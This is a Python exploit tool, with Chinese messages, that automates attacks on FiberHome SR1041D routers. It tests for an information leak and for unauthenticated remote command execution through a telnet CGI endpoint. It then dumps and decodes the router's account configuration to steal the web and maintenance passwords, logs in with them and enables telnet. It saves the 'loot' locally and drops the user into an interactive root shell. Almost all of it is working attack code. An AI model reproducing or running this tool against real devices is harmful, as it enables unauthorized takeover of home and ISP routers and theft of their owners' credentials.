#!/usr/bin/env python3
import argparse
import base64
import getpass
import hashlib
import html
import json
import os
import re
import shlex
import socket
try:
    import readline
except ImportError:
    readline = None
import subprocess
import sys
import urllib.parse
import urllib.request
from datetime import datetime
from pathlib import Path

ROOT = Path(__file__).resolve().parent
sys.path.insert(0, str(ROOT))
import fh

默认IP = ""
默认网页用户名 = ""
默认网页密码 = ""
默认root密码 = ""
默认telnet密钥 = ""
默认超时 = 15
默认输出目录 = "loot"

UA = fh.UA
CONFIG_PATH = "/var/InternetGatewayDevice/DeviceInfo/X_FH_Account/X_FH_WebUserInfo/property.conf"
ACCOUNT_FIELDS = [
    "WebSuperUsername",
    "WebSuperPassword",
    "WebUsername",
    "WebPassword",
    "Enable",
]
ACCOUNT_LABELS = {
    "WebSuperUsername": "维护账号",
    "WebSuperPassword": "维护密码",
    "WebUsername": "用户账号",
    "WebPassword": "用户密码",
    "Enable": "启用",
}


class 中文参数解析器(argparse.ArgumentParser):
    def format_usage(self):
        return super().format_usage().replace("usage: ", "用法：", 1)

    def format_help(self):
        return super().format_help().replace("usage: ", "用法：", 1)


def normalize_target(value):
    if "://" not in value:
        value = "http://" + value
    parts = urllib.parse.urlsplit(value)
    if not parts.hostname:
        raise ValueError("无效目标")
    return "%s://%s" % (parts.scheme, parts.netloc), parts.hostname


def clean_text(value):
    value = html.unescape(value)
    value = re.sub(r"(?i)<br\s*/?>", "\n", value)
    value = re.sub(r"<[^>]+>", "", value)
    return value.strip()


def is_power_command(command):
    for part in re.split(r"\s*(?:;|&&|\|\|)\s*", command):
        words = part.split()
        while words:
            name = os.path.basename(words[0].strip("'\""))
            if name in ("sudo", "doas", "busybox", "env") or name.startswith("-"):
                words.pop(0)
                continue
            break
        if not words:
            continue
        name = os.path.basename(words[0].strip("'\""))
        if name in ("reboot", "shutdown", "poweroff", "halt", "kexec"):
            return True
        if name in ("init", "telinit") and any(word in ("0", "6") for word in words[1:]):
            return True
        if name == "systemctl" and any(word in ("reboot", "poweroff", "halt") for word in words[1:]):
            return True
    return False


def rce_exec(base, command, timeout):
    target = base.rstrip("/") + "/cgi-bin/shortcut_telnet.cgi?" + urllib.parse.quote(command, safe="")
    req = urllib.request.Request(target, headers={"User-Agent": UA})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as response:
            return response.status, clean_text(response.read().decode("utf-8", "replace"))
    except Exception as exc:
        return "ERR", repr(exc)


def parse_accounts(raw):
    tokens = re.findall(r"[\x20-\x7e]+", raw.decode("latin-1", "replace"))
    if "Enable" in tokens:
        start = tokens.index("Enable")
        try:
            start = tokens.index("Subscriber", start) + 1
        except ValueError:
            start = start + 1
        values = tokens[start:start + len(ACCOUNT_FIELDS)]
        if len(values) == len(ACCOUNT_FIELDS):
            return dict(zip(ACCOUNT_FIELDS, values))
    return {}


def decode_config(output):
    joined = "".join(output.split())
    candidates = [joined]
    candidates.extend(re.findall(r"[A-Za-z0-9+/=]{64,}", output))
    for candidate in candidates:
        candidate = candidate.rstrip("=")
        candidate += "=" * (-len(candidate) % 4)
        try:
            raw = base64.b64decode(candidate, validate=False)
        except Exception:
            continue
        if parse_accounts(raw):
            return raw
    return b""


def extract_config(base, timeout):
    for command in ("base64 %s" % CONFIG_PATH, "cat %s | base64" % CONFIG_PATH):
        status, output = rce_exec(base, command, timeout)
        if status == "ERR":
            continue
        raw = decode_config(output)
        if raw:
            return raw, output
    return b"", ""


def check_telnet(host, timeout=3):
    try:
        with socket.create_connection((host, 23), timeout=timeout):
            return True
    except OSError:
        return False


def enable_telnet(base, key, timeout):
    target = base.rstrip("/") + "/telnet?enable=1&key=" + urllib.parse.quote(key, safe="")
    req = urllib.request.Request(target, headers={"User-Agent": UA})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as response:
            return response.status, clean_text(response.read().decode("utf-8", "replace"))
    except Exception as exc:
        return "ERR", repr(exc)


def web_login(base, username, password, timeout):
    fh.set_base(base)
    status, body = fh.call("get_refresh_sessionid", timeout=timeout)
    if status == "ERR":
        return {"success": False, "error": body}
    try:
        sessionid = json.loads(body).get("sessionid")
    except (ValueError, AttributeError):
        return {"success": False, "error": body}
    if not sessionid:
        return {"success": False, "error": body}
    params = {
        "username": username,
        "loginpd": hashlib.sha256(password.encode()).hexdigest(),
        "port": 0,
        "sessionid": sessionid,
    }
    status, body = fh.call("do_login", params, post=True, timeout=timeout)
    if status == "ERR":
        return {"success": False, "error": body}
    try:
        data = json.loads(body)
    except ValueError:
        return {"success": False, "error": body}
    result = data.get("login_result")
    return {
        "success": str(result) == "0",
        "login_result": result,
        "sessionid": sessionid,
        "response": data,
    }


def login_candidates(args, accounts):
    seen = set()
    result = []
    if args.web_user and args.web_password:
        result.append((args.web_user, args.web_password, "手动输入"))
        seen.add((args.web_user, args.web_password))
    if args.web_user and not args.web_password:
        for user_field, pass_field in (("WebUsername", "WebPassword"), ("WebSuperUsername", "WebSuperPassword")):
            if accounts.get(user_field) == args.web_user:
                pair = (accounts[user_field], accounts.get(pass_field, ""))
                if pair[1] and pair not in seen:
                    result.append((pair[0], pair[1], "配置提取"))
                    seen.add(pair)
    for user_field, pass_field in (("WebUsername", "WebPassword"), ("WebSuperUsername", "WebSuperPassword")):
        user = accounts.get(user_field)
        password = accounts.get(pass_field)
        if not user or not password:
            continue
        pair = (user, password)
        if pair in seen:
            continue
        result.append((user, password, "配置提取"))
        seen.add(pair)
    return result


def ask(prompt):
    try:
        return input(prompt).strip()
    except (EOFError, KeyboardInterrupt):
        print()
        return ""


def ask_secret(prompt):
    try:
        if sys.stdin.isatty():
            return getpass.getpass(prompt)
        return input(prompt).strip()
    except (EOFError, KeyboardInterrupt):
        print()
        return ""


def write_private(path, data):
    if isinstance(data, bytes):
        path.write_bytes(data)
    else:
        path.write_text(data, encoding="utf-8")
    path.chmod(0o600)


def read_loot_identity(folder):
    try:
        report = json.loads((folder / "report.json").read_text(encoding="utf-8"))
    except (OSError, ValueError):
        report = {}
    accounts = report.get("findings", {}).get("config", {}).get("accounts", {}) or {}
    user = accounts.get("WebUsername", "")
    password = accounts.get("WebPassword", "")
    if user and password:
        return user, password
    try:
        lines = (folder / "credentials.txt").read_text(encoding="utf-8").splitlines()
    except OSError:
        return None
    values = {}
    for line in lines:
        for separator in ("：", ":"):
            if separator in line:
                label, value = line.split(separator, 1)
                values[label.strip()] = value.strip()
                break
    user = values.get("用户账号") or values.get("WebUsername") or ""
    password = values.get("用户密码") or values.get("WebPassword") or ""
    if user and password:
        return user, password
    return None


def find_reusable_loot(loot_root, slug, identity):
    if not identity or not loot_root.is_dir():
        return None
    matches = []
    for folder in loot_root.glob("%s-*" % slug):
        if folder.is_dir() and read_loot_identity(folder) == identity:
            matches.append(folder)
    if not matches:
        return None
    return max(matches, key=lambda folder: (folder.stat().st_mtime, folder.name))


def make_loot_dir(loot_root, slug, stamp):
    loot_root.mkdir(parents=True, exist_ok=True)
    loot_root.chmod(0o700)
    folder = loot_root / ("%s-%s" % (slug, stamp))
    index = 2
    while folder.exists():
        folder = loot_root / ("%s-%s-%d" % (slug, stamp, index))
        index += 1
    folder.mkdir()
    folder.chmod(0o700)
    return folder


def telnet_shell(host, password, key):
    env = os.environ.copy()
    env["TARGET_PASS"] = password
    env["TARGET_USER"] = "root"
    if key:
        env["TELNET_KEY"] = key
    return subprocess.call([str(ROOT / "scripts" / "target_shell.sh"), host], env=env)


def rce_shell(base, host, timeout):
    print("RCE shell：命令以 root 权限执行，输入 exit 退出。")
    if readline:
        readline.set_history_length(1000)
    cwd = "/www/cgi-bin"
    status, output = rce_exec(base, "pwd", timeout)
    if status != "ERR":
        lines = [line.strip() for line in output.splitlines() if line.strip()]
        if lines:
            cwd = lines[-1]
    marker = "__AUTOPWN_CWD_%s__" % os.urandom(4).hex()
    while True:
        try:
            line = input("rce@%s:%s# " % (host, cwd))
        except EOFError:
            print()
            return 0
        except KeyboardInterrupt:
            print()
            return 0
        if not line.strip():
            continue
        if line.strip() in ("exit", "quit"):
            return 0
        if is_power_command(line):
            rce_exec(base, line, min(timeout, 5))
            print("服务器已重启或已关机，脚本已退出，请稍后再重试。")
            return 0
        wrapped = "cd %s 2>/dev/null; %s; printf '\\n%s%%s\\n' \"$PWD\"" % (shlex.quote(cwd), line, marker)
        status, output = rce_exec(base, wrapped, timeout)
        if marker in output:
            output, new_cwd = output.rsplit(marker, 1)
            new_cwd = new_cwd.strip().splitlines()
            if new_cwd:
                cwd = new_cwd[0]
            output = output.rstrip()
        if output:
            print(output)
        if status == "ERR":
            print("[-] %s" % output, file=sys.stderr)


def main():
    parser = 中文参数解析器(description="FiberHome SR1041D 一键漏洞扫描与 shell", add_help=False)
    parser._positionals.title = "位置参数"
    parser._optionals.title = "选项"
    parser.add_argument("-h", "--help", action="help", help="显示帮助并退出")
    parser.add_argument("target", nargs="?", default=默认IP or None, help="路由器 IP 或 URL")
    parser.add_argument("-i", "--interactive", action="store_true", help="缺少参数时进行询问")
    parser.add_argument("--web-user", "--username", dest="web_user", help="网页用户名")
    parser.add_argument("--web-password", "--password", dest="web_password", help="网页密码")
    parser.add_argument("--root-password", "--root-pass", dest="root_password", help="root/telnet 密码")
    parser.add_argument("--telnet-key", help="telnet 开启密钥")
    parser.add_argument("--loot", default=默认输出目录, help="本地输出目录")
    parser.add_argument("--timeout", type=int, default=默认超时, help="HTTP 超时时间")
    parser.add_argument("--show-secrets", action="store_true", help="打印提取到的密码")
    shell_group = parser.add_mutually_exclusive_group()
    shell_group.add_argument("--shell", dest="shell", action="store_true", default=None, help="扫描后进入 shell")
    shell_group.add_argument("--no-shell", dest="shell", action="store_false", help="扫描后不进入 shell")
    args = parser.parse_args()
    interactive = args.interactive or args.target is None
    if interactive and not args.target:
        while True:
            args.target = ask("请输入路由器 IP：")
            if args.target:
                break
            print("IP 不能为空")
            if not sys.stdin.isatty():
                parser.error("需要路由器 IP")
    if not args.target:
        parser.error("需要路由器 IP")

    base, host = normalize_target(args.target)
    web_user = args.web_user or os.environ.get("ROUTER_USER") or 默认网页用户名
    web_password = args.web_password or os.environ.get("ROUTER_PASS") or 默认网页密码
    root_password = args.root_password or os.environ.get("TARGET_PASS") or 默认root密码
    telnet_key = args.telnet_key or os.environ.get("TELNET_KEY") or 默认telnet密钥
    if interactive and web_user and not web_password:
        web_password = ask_secret("网页密码：")

    loot_root = Path(args.loot).expanduser()
    slug = re.sub(r"[^A-Za-z0-9_.-]+", "_", host)

    report = {
        "target": base,
        "host": host,
        "timestamp": datetime.now().isoformat(timespec="seconds"),
        "findings": {},
    }
    print("[+] 目标：%s" % base)

    fh.set_base(base)
    status, body = fh.call("get_web_config", timeout=args.timeout)
    info = None
    if status != "ERR":
        try:
            info = json.loads(body)
        except ValueError:
            info = None
    if info:
        report["findings"]["info_leak"] = {"vulnerable": True, "data": info}
        print("[+] 信息泄露：%s %s %s" % (info.get("modeName", "?"), info.get("SoftwareVersion", "?"), info.get("operatorsname", "?")))
    else:
        report["findings"]["info_leak"] = {"vulnerable": False, "status": status, "body": body[:500]}
        print("[-] 信息泄露：无响应")

    marker = "AUTOPWN_%s" % os.urandom(6).hex()
    rce_status, rce_output = rce_exec(base, "echo %s" % marker, args.timeout)
    rce_ok = rce_status != "ERR" and marker in rce_output
    report["findings"]["rce"] = {
        "vulnerable": rce_ok,
        "status": rce_status,
        "sample": rce_output[:300],
    }
    print("[+] 预认证 RCE" if rce_ok else "[-] 预认证 RCE：未发现标记")

    telnet_enabled = False
    if telnet_key:
        enable_status, enable_output = enable_telnet(base, telnet_key, args.timeout)
        telnet_enabled = enable_status != "ERR"
        report["findings"]["telnet_enable"] = {
            "attempted": True,
            "status": enable_status,
            "body": enable_output[:300],
        }
    telnet_open = check_telnet(host)
    report["findings"]["telnet"] = {"open": telnet_open, "enabled": telnet_enabled}
    print("[+] telnet：开放" if telnet_open else "[-] telnet：关闭")

    accounts = {}
    raw_config = b""
    config_output = ""
    if rce_ok:
        raw_config, config_output = extract_config(base, args.timeout)
        if raw_config:
            accounts = parse_accounts(raw_config)
            report["findings"]["config"] = {
                "extracted": True,
                "accounts": accounts,
            }
            print("[+] 配置：提取到 %d 个字段" % len(accounts))
        else:
            report["findings"]["config"] = {"extracted": False, "sample": config_output[:500]}
            print("[-] 配置：提取失败")

    if interactive and not accounts and not (web_user and web_password):
        web_user = ask("网页用户名（留空跳过网页登录）：")
        if web_user:
            web_password = ask_secret("网页密码：")
    args.web_user = web_user
    args.web_password = web_password

    login_result = None
    login_pair = None
    candidates = login_candidates(args, accounts)
    for username, password, source in candidates:
        result = web_login(base, username, password, args.timeout)
        result["user"] = username
        result["source"] = source
        login_result = result
        if result.get("success"):
            login_pair = (username, password)
            print("[+] 网页登录：%s" % username)
            break
    if login_result is None:
        report["findings"]["web_login"] = {"attempted": False}
        print("[-] 网页登录：没有可用凭据")
    else:
        report["findings"]["web_login"] = login_result
        if not login_result.get("success"):
            print("[-] 网页登录：失败")

    identity = login_pair
    if not identity:
        candidate = (accounts.get("WebUsername", ""), accounts.get("WebPassword", ""))
        if all(candidate):
            identity = candidate
    if not identity:
        candidate = (web_user, web_password)
        if all(candidate):
            identity = candidate
    loot_dir = find_reusable_loot(loot_root, slug, identity)
    if loot_dir:
        print("[+] 复用输出目录：%s" % loot_dir)
    else:
        loot_dir = make_loot_dir(loot_root, slug, datetime.now().strftime("%Y%m%d-%H%M%S"))
        print("[+] 输出目录：%s" % loot_dir)
    if info:
        write_private(loot_dir / "web_config.json", json.dumps(info, ensure_ascii=False, indent=2) + "\n")
    if raw_config:
        write_private(loot_dir / "property.conf", raw_config)
        write_private(loot_dir / "property.conf.b64", base64.b64encode(raw_config))

    if accounts:
        lines = ["%s：%s" % (ACCOUNT_LABELS.get(field, field), accounts.get(field, "")) for field in ACCOUNT_FIELDS]
        write_private(loot_dir / "credentials.txt", "\n".join(lines) + "\n")
        if args.show_secrets:
            print("\n".join(lines))
        else:
            print("[+] 凭据已保存：%s" % (loot_dir / "credentials.txt"))

    summary = [
        "目标：%s" % base,
        "时间：%s" % report["timestamp"],
        "信息泄露：%s" % bool(info),
        "RCE：%s" % rce_ok,
        "telnet 开放：%s" % telnet_open,
        "配置：%s" % bool(accounts),
        "网页登录：%s" % bool(login_result and login_result.get("success")),
    ]
    write_private(loot_dir / "findings.txt", "\n".join(summary) + "\n")
    write_private(loot_dir / "report.json", json.dumps(report, ensure_ascii=False, indent=2) + "\n")

    interactive_shell = args.shell if args.shell is not None else sys.stdin.isatty()
    if not interactive_shell:
        return 0
    logged_in = bool(login_result and login_result.get("success"))
    if interactive and not root_password and not logged_in and (rce_ok or telnet_open or telnet_key):
        label = "root/telnet 密码（留空用 RCE shell）：" if rce_ok else "root/telnet 密码（留空跳过 shell）："
        root_password = ask_secret(label)
    if root_password and (telnet_open or telnet_key):
        print("[+] 正在进入 telnet shell")
        code = telnet_shell(host, root_password, telnet_key)
        if code == 0:
            return 0
        if rce_ok:
            print("[+] 改用 RCE shell")
            return rce_shell(base, host, args.timeout)
        return code
    if rce_ok:
        return rce_shell(base, host, args.timeout)
    if root_password:
        return telnet_shell(host, root_password, telnet_key)
    print("[-] 无法进入 shell：RCE 不可用且没有 root 密码")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
